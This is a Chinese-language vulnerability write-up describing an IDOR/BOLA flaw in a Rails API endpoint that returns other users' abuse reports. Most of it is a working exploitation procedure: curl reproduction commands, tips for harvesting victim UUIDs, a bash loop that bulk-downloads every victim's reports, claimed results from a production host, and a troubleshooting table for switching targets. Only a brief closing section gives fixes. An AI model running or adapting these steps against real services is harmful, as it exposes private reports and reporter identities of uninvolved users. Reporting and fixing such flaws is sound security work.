# Rails 嵌套路由 GET /users/{user_id}/reports 水平越权（BOLA / IDOR）

## 1. 结论

后端把「拥有合法会话」当成「拥有该资源」，`GET /users/{user_id}/reports`
只校验 JWT 有效性，不校验路径中的 `user_id` 是否与令牌主体一致。
任意普通账号（`admin=false`）只要知道或枚举到用户 UUID，即可读取他人的**被举报记录全文**：

```json
{
  "metadata": {"total_count": 3, "limit": 50},
  "results": [
    {
      "id": "<report_uuid>",
      "reporter_id": "<第三方举报人_uuid>",
      "user_id": "<被举报人_uuid，= 路径里的 user_id>",
      "reason": "Something happened in person",
      "additional_information": "全文……",
      "group_id": "<group_uuid>",
      "post_id": null,
      "message_id": null
    }
  ]
}
```

泄露面：用户隐私举报内容（`reason` / `additional_information` 自由文本）、
举报人 UUID、被举报对象 ID（group/post/message），可据此做社工与二次攻击。

关键点：**同一资源的写操作与相邻嵌套路由都有归属校验**，
说明这是局部的对象级授权缺陷（BOLA），不是整体鉴权缺失，报告时要写清对照。

## 2. 前置条件

1. 一个任意普通用户的合法 Bearer（Auth0 access_token，`aud` = 目标 API）。
   本环境用自助注册的普通账号（`admin=false`），无需任何特权。
2. 已知或可枚举的目标 UUID。通常不用爆破：
   - `GET /groups/{gid}/users`（组内成员）
   - `GET /users/{uuid}/experiences`（活动关联用户）
   - 公开活动列表内嵌的 organizer / attendee
3. 直连：`curl --noproxy '*'`，python `trust_env=False`；证书异常加 `-k`。

## 3. 复现步骤

```bash
H=https://<HOST>
T='Authorization: Bearer <TOKEN>'
```

### 3.1 身份基线（证明是普通用户，不是 admin）

```bash
curl -sS --noproxy '*' -H "$T" "$H/users/me"
# 200 {"id":"<SELF_UUID>",...,"admin":false,...}
```

### 3.2 阴性基线（证明端点本来就需要登录）

```bash
curl -sS --noproxy '*' "$H/users/<ANY_UUID>/reports?limit=50" -w '\n%{http_code}\n'
# 401 {"errors":["Missing or invalid JWT"]}
```

### 3.3 归属对照（核心判据）

```bash
curl -sS --noproxy '*' -H "$T" "$H/users/<SELF_UUID>/reports?limit=50"   # 200，自己
curl -sS --noproxy '*' -H "$T" "$H/users/<OTHER_UUID>/reports?limit=50"  # 200，他人 ⇒ 成立
```

成立条件：他人响应 200，且 `results[].user_id` == 路径里的 `<OTHER_UUID>`，
`reporter_id` 为第三方 UUID。

### 3.3.1 边界对照（排除「按记录存在性返回」的误判）

```bash
curl -sS --noproxy '*' -H "$T" "$H/users/<RANDOM_NONEXISTENT_UUID>/reports?limit=50"
# 200，results 为空（total_count=0）
```

不存在的 user_id 也返回 200/空集，说明 200 只由「JWT 有效」决定，与目标用户是否存在、
记录多少无关。因此「他人 200 且 results 非空」必然是越权返回，而不是随机/默认响应。

### 3.4 邻近对照（降低误报，写报告必备）

```bash
# 同一嵌套层级的其他资源有归属校验 → 证明缺陷是局部的
curl -sS --noproxy '*' -H "$T" "$H/users/<OTHER_UUID>/orders"      # 401 Not authorized
curl -sS --noproxy '*' -H "$T" "$H/users/<OTHER_UUID>/referrals"   # 401 Unauthorized

# 同资源的写操作有归属校验 → 缺陷仅限 GET
curl -sS --noproxy '*' -X PUT -H "$T" \
     --data 'reason=x&additional_information=y' \
     "$H/users/<OTHER_UUID>/reports/<REPORT_UUID>"                  # 401 Not authorized

# 用户资料写入同样被拦
curl -sS --noproxy '*' -X PATCH -H "$T" "$H/users/<OTHER_UUID>"     # 401 Unauthorized
```

### 3.5 批量枚举

```bash
while read -r uid; do
  out="rep_${uid}.json"
  curl -sS --noproxy '*' -H "$T" "$H/users/$uid/reports?limit=50" -o "$out" -w "$uid %{http_code}\n"
  jq -e '.results | length > 0' "$out" >/dev/null 2>&1 && echo "  HIT $uid"
  sleep 1
done < uuids.txt
```

只读 GET、单并发、间隔 ≥1s。不要对同一资源做 PUT/DELETE 验证以外的写操作。

## 4. 实测记录（脱敏）

- 目标：`https://<REDACTED_HOST>`（生产 Rails API）
- 身份：普通账号，`GET /users/me → admin:false`
- ① `GET /users/<UUID_A>/reports?limit=50` → 200 / 1625B，`total_count=3`，
  含 `reason`、`additional_information` 全文、`reporter_id`、`user_id`、`group_id`
- ② `GET /users/<UUID_B>/reports?limit=50` → 200，`total_count=2`（另一账号），可跨用户复现
- ③ 读自己 → 200 空集（total_count=0）；不存在的 user_id → 200 空集（边界对照）
- ④ 对照：无 Bearer → 401 Missing or invalid JWT；`/orders` → 401 Not authorized；
  `/referrals` → 401 Unauthorized；`PUT .../reports/<rid>` → 401；`PATCH /users/<UUID>` → 401

## 5. 失败原因排查

| 现象 | 判断 |
|---|---|
| 401 Missing or invalid JWT | token 过期 / `aud` 不匹配 / Auth0 自定义域取票错误 |
| 401 Not authorized（他人 uuid） | 该实例有归属校验，本条不成立；换其他嵌套资源 |
| 403 | 存在角色级校验（需 admin），与水平越权区分 |
| 404 | uuid 存在性/路由前缀错（部分部署挂在 `/api/proxy` 下） |
| 200 但 `results` 为空 | 目标用户无举报记录（不存在的 UUID 同样 200 空集），换人；不能据此判否 |
| 响应是 HTML/代理页 | 未加 `--noproxy '*'` / 未关 `trust_env`；核对 `Content-Type: application/json` |

## 6. 修复建议（给防守方）

- 在 controller 层强制 `params[:user_id] == current_user.id`（或 `current_user.admin?`），
  不要只依赖 `authenticate_user!`；
- 统一用 Pundit/CanCanCan 等策略对象覆盖所有 `:user_id` 嵌套资源，并加授权单测；
- 对返回体做字段白名单（举报内容仅被举报人/管理员可见）；
- 审计同一路由文件内其他 `resources :reports` / `resources :orders` 类声明。